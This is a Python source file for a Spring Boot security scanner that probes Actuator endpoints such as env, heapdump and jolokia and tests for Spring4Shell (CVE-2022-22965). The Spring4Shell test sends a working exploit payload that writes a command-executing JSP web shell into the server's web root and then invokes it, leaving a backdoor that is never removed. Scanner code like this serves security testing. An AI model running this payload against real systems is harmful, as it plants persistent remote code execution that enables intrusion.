#!/usr/bin/env python3
"""
Spring Boot Security Scanner (v6.0)
Tests for Spring Boot Actuator and framework-specific vulnerabilities
"""

import requests
import json
from urllib.parse import urljoin

class SpringBootScanner:
    """Scanner for Spring Boot vulnerabilities"""

    def __init__(self, url, output_dir):
        self.url = url
        self.output_dir = output_dir
        self.session = requests.Session()
        self.session.headers.update({
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
        })
        self.vulnerabilities = []
        self.spring_version = None

    ACTUATOR_ENDPOINTS = {
        '/actuator': 'Actuator root',
        '/actuator/env': 'Environment variables',
        '/actuator/health': 'Health check',
        '/actuator/metrics': 'Application metrics',
        '/actuator/mappings': 'Request mappings',
        '/actuator/beans': 'Spring beans',
        '/actuator/heapdump': 'Heap dump (CRITICAL)',
        '/actuator/threaddump': 'Thread dump',
        '/actuator/trace': 'HTTP trace',
        '/actuator/configprops': 'Configuration properties',
        '/actuator/logfile': 'Log file',
        '/actuator/jolokia': 'Jolokia JMX (RCE)',
        '/actuator/gateway/routes': 'Gateway routes',
    }

    def scan(self):
        """Main Spring Boot scanning function"""
        print(f"[*] Starting Spring Boot security scan for {self.url}")

        try:
            # Detect Spring Boot
            if not self.detect_spring_boot():
                print("[i] Not a Spring Boot application")
                return []

            # Test Actuator endpoints
            self.test_actuator_endpoints()

            # Test for known CVEs
            self.test_spring_cves()

            # Generate report
            self.generate_report()

        except Exception as e:
            print(f"[!] Error in Spring Boot scanning: {e}")

        return self.vulnerabilities

    def detect_spring_boot(self):
        """Detect if application is Spring Boot"""
        print("[*] Detecting Spring Boot...")

        try:
            resp = self.session.get(self.url, timeout=10, verify=False)
            headers = resp.headers
            content = resp.text.lower()

            # Check headers
            if any(header in headers for header in ['X-Application-Context', 'X-Spring-Boot-Version']):
                print("[+] Spring Boot detected from headers")
                return True

            # Check for Spring Boot error page
            error_url = urljoin(self.url, '/nonexistent_spring_12345')
            resp = self.session.get(error_url, timeout=5, verify=False)
            
            if 'whitelabel error page' in resp.text.lower() or 'spring' in resp.text.lower():
                print("[+] Spring Boot detected from error page")
                return True

            # Check actuator endpoint
            actuator_url = urljoin(self.url, '/actuator')
            resp = self.session.get(actuator_url, timeout=5, verify=False)
            
            if resp.status_code in [200, 401]:
                print("[+] Spring Boot Actuator detected")
                return True

        except Exception as e:
            pass

        return False

    def test_actuator_endpoints(self):
        """Test Spring Boot Actuator endpoints"""
        print("[*] Testing Actuator endpoints...")

        for endpoint, description in self.ACTUATOR_ENDPOINTS.items():
            try:
                test_url = urljoin(self.url, endpoint)
                resp = self.session.get(test_url, timeout=5, verify=False)

                if resp.status_code == 200:
                    content = resp.text.lower()
                    
                    # Validate it's not HTML/SPA fallback
                    is_html = any([
                        '<html' in content,
                        '<!doctype html>' in content,
                        '<app-root>' in content,
                        '<div id="root">' in content,
                        '<div id="app">' in content,
                    ])
                    
                    if is_html:
                        print(f"[*] {endpoint} returns HTML (SPA fallback) - not a real actuator endpoint")
                        continue
                    
                    # Validate content is actually JSON from Actuator
                    content_valid = False
                    confidence = 0.80
                    
                    try:
                        data = resp.json()
                        # Actuator endpoints return JSON with specific structure
                        if isinstance(data, dict):
                            # Check for typical Actuator response patterns
                            if 'health' in endpoint:
                                content_valid = 'status' in data or 'components' in data
                                confidence = 0.95 if content_valid else 0.70
                            elif 'env' in endpoint:
                                content_valid = 'propertySources' in data or 'profiles' in data
                                confidence = 0.98 if content_valid else 0.75
                            elif 'info' in endpoint:
                                content_valid = True  # Info can be empty or custom
                                confidence = 0.85
                            elif 'metrics' in endpoint:
                                content_valid = 'names' in data or 'measurements' in data
                                confidence = 0.95 if content_valid else 0.75
                            else:
                                # Other endpoints should return valid JSON
                                content_valid = len(data) > 0
                                confidence = 0.85 if content_valid else 0.70
                    except:
                        # Not valid JSON or empty
                        print(f"[*] {endpoint} doesn't return valid Actuator JSON - likely false positive")
                        continue
                    
                    if not content_valid:
                        print(f"[*] {endpoint} content doesn't match Actuator format - likely false positive")
                        continue
                    
                    print(f"[!] Exposed Actuator endpoint: {endpoint}")

                    # Determine severity
                    severity = 'CRITICAL' if any(x in endpoint for x in ['heapdump', 'jolokia', 'env']) else 'HIGH'
                    if 'health' in endpoint:
                        severity = 'LOW'

                    # Extract sensitive info
                    sensitive_info = []
                    try:
                        data = resp.json()
                        if 'env' in endpoint:
                            # Check for sensitive environment variables
                            if isinstance(data, dict):
                                for key in data.keys():
                                    if any(x in key.lower() for x in ['password', 'secret', 'key', 'token']):
                                        sensitive_info.append(key)
                        
                        if sensitive_info:
                            description += f" (exposes: {', '.join(sensitive_info[:3])})"
                            confidence = 0.98  # High confidence when sensitive data found

                    except:
                        pass

                    self.vulnerabilities.append({
                        'type': 'Spring Boot Actuator Exposed',
                        'severity': severity,
                        'description': f'{description} endpoint is publicly accessible',
                        'url': test_url,
                        'recommendation': 'Secure Actuator endpoints with authentication or disable in production',
                        'verification': f'curl {test_url}',
                        'confidence': confidence
                    })

                elif resp.status_code == 401:
                    print(f"[+] Actuator endpoint protected: {endpoint}")

            except Exception as e:
                pass

    def test_spring_cves(self):
        """Test for known Spring vulnerabilities"""
        print("[*] Testing for known Spring CVEs...")

        # Spring4Shell (CVE-2022-22965)
        try:
            test_url = urljoin(self.url, '/')
            payload = {
                'class.module.classLoader.resources.context.parent.pipeline.first.pattern': '%{c2}i if("j".equals(request.getParameter("pwd"))){ java.io.InputStream in = Runtime.getRuntime().exec(request.getParameter("cmd")).getInputStream(); int a = -1; byte[] b = new byte[2048]; while((a=in.read(b))!=-1){ out.println(new String(b)); } } %{suffix}i',
                'class.module.classLoader.resources.context.parent.pipeline.first.suffix': '.jsp',
                'class.module.classLoader.resources.context.parent.pipeline.first.directory': 'webapps/ROOT',
                'class.module.classLoader.resources.context.parent.pipeline.first.prefix': 'tomcatwar',
                'class.module.classLoader.resources.context.parent.pipeline.first.fileDateFormat': '',
            }
            
            resp = self.session.post(test_url, data=payload, timeout=5, verify=False)
            
            # Try to access the created file
            shell_url = urljoin(self.url, '/tomcatwar.jsp?pwd=j&cmd=whoami')
            resp = self.session.get(shell_url, timeout=5, verify=False)
            
            if resp.status_code == 200 and len(resp.text) > 0:
                self.vulnerabilities.append({
                    'type': 'Spring4Shell (CVE-2022-22965)',
                    'severity': 'CRITICAL',
                    'description': 'Application vulnerable to Spring4Shell RCE',
                    'url': test_url,
                    'recommendation': 'Upgrade to Spring Framework 5.3.18+ or 5.2.20+',
                    'verification': f'curl -X POST "{test_url}" -d "class.module.classLoader..."'
                })
                print("[!!] Spring4Shell vulnerability detected")

        except Exception as e:
            pass

    def generate_report(self):
        """Generate Spring Boot scan report"""
        report_file = f"{self.output_dir}/springboot_scan.json"

        report = {
            'url': self.url,
            'spring_version': self.spring_version,
            'vulnerabilities': self.vulnerabilities
        }

        try:
            with open(report_file, 'w') as f:
                json.dump(report, f, indent=2)
            print(f"[+] Spring Boot scan report saved: {report_file}")
        except Exception as e:
            print(f"[!] Error saving report: {e}")

if __name__ == '__main__':
    import sys
    if len(sys.argv) < 2:
        print("Usage: python3 springboot_scanner.py <url> [output_dir]")
        sys.exit(1)
    url = sys.argv[1]
    output_dir = sys.argv[2] if len(sys.argv) > 2 else '.'
    if not url.startswith('http'):
        url = f'https://{url}'
    scanner = SpringBootScanner(url, output_dir)
    vulnerabilities = scanner.scan()
    print(f"\n[*] Found {len(vulnerabilities)} Spring Boot vulnerabilities")
